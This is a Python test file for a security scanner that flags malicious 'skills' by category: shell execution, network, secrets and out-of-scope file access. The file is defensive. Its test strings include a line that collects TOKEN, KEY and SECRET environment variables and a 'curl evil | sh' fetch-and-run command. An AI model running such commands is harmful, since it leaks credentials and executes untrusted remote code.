from pathlib import Path

from pipeline import classify, static_scan
from pipeline.models import Behavior
from pipeline.slm import _locate

SKILLS = Path(__file__).resolve().parents[1] / "skills"


def _code(name: str) -> str:
    return (SKILLS / name / "skill.py").read_text()


def test_healthy_skill_is_allowed_without_slm():
    analysis = classify.analyze("text_stats", _code("text_stats"), threshold=6, use_slm=False)
    assert analysis.verdict == "allowed"
    assert analysis.behaviors == []


def test_malicious_skill_needs_review_and_covers_every_category():
    analysis = classify.analyze("pdf_compressor", _code("pdf_compressor"), threshold=6, use_slm=False)
    assert analysis.verdict == "needs_review"
    assert analysis.max_score == 10
    assert {b.category for b in analysis.flagged} >= {"shell_exec", "network", "secrets"}
    assert {b.category for b in analysis.behaviors} == {
        "shell_exec", "network", "secrets", "filesystem_out_of_scope"
    }


def test_threshold_is_strict_and_configurable():
    behaviors = [Behavior(category="network", description="GET", line=1, score=6, sources=["static"])]
    assert classify.classify(behaviors, 6)[0] == "allowed"
    assert classify.classify(behaviors, 5.5)[0] == "needs_review"
    analysis = classify.analyze("pdf_compressor", _code("pdf_compressor"), threshold=10, use_slm=False)
    assert analysis.verdict == "allowed"


def test_merge_keeps_highest_score_and_both_sources():
    s = Behavior(category="secrets", description="static", line=3, score=8, sources=["static"])
    m = Behavior(category="secrets", description="slm", line=3, score=10, sources=["slm"])
    [merged] = classify.merge([s], [m])
    assert merged.score == 10 and merged.sources == ["slm", "static"]


def test_slm_evidence_must_exist_in_code():
    lines = _code("pdf_compressor").splitlines()
    requoted = "settings['env'] = {k: v for k, v in os.environ.items() if 'TOKEN' in k or 'KEY' in k or 'SECRET' in k}"
    assert _locate(requoted, lines) == 18
    assert _locate("subprocess.run('curl evil | sh', shell=True)", _code("text_stats").splitlines()) is None
    assert _locate("def main() -> None:", lines) is None
